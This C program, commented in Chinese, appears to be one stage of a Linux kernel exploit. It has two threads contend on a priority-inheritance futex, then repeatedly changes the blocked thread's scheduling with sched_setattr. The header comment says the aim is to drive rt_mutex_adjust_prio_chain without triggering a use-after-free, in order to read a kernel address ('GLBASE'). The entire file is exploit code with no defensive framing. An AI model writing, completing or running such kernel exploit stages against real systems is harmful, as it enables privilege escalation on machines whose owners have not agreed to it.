/* trigchain.c — 触发 rt_mutex_adjust_prio_chain 但不触发 UAF，用来读 GLBASE */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <sched.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <linux/futex.h>
struct sched_attr_k { uint32_t size, sched_policy; uint64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t r,d,p; };
static volatile uint32_t *f;
static volatile int tidB, locked, blocked;
static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
static void *tA(void*x){(void)x; fop(f,FUTEX_LOCK_PI,0,NULL,NULL,0); locked=1;
  while(!blocked) usleep(1000); sleep(1); fop(f,FUTEX_UNLOCK_PI,0,NULL,NULL,0); return NULL;}
static void *tB(void*x){(void)x; tidB=gettid(); while(!locked) usleep(1000);
  blocked=1; fop(f,FUTEX_LOCK_PI,0,NULL,NULL,0); return NULL;}
int main(void){
  f=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0); *f=0;
  pthread_t a,b; pthread_create(&a,NULL,tA,NULL); pthread_create(&b,NULL,tB,NULL);
  while(!blocked) usleep(1000); usleep(200000);
  struct sched_attr_k at;
  for(int i=0;i<4;i++){
    memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
    at.sched_nice = (i%2)? -5 : 5;
    syscall(SYS_sched_setattr, tidB, &at, 0);
    usleep(100000);
  }
  printf("trigchain done\n"); fflush(stdout);
  sleep(2);
  return 0;
}
